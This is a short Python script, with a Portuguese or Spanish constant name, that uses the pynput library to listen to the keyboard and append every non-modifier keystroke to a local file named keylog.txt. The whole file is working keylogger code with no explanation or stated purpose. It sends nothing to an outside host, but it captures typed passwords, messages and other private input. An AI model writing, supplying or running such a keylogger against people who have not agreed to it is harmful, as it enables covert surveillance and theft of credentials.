from pynput import keyboard

IGNORAR = {
    keyboard.Key.ctrl,
    keyboard.Key.alt,
    keyboard.Key.tab,
    keyboard.Key.shift,
    keyboard.Key.caps_lock,
    keyboard.Key.cmd
}

def on_press(key):
    if key not in IGNORAR:
        try:
            with open("keylog.txt", "a") as f:
                f.write(f"{key.char}")
        except AttributeError:
            with open("keylog.txt", "a") as f:
                f.write(f"{key}\n")
with keyboard.Listener(on_press=on_press) as listener:
    listener.join()
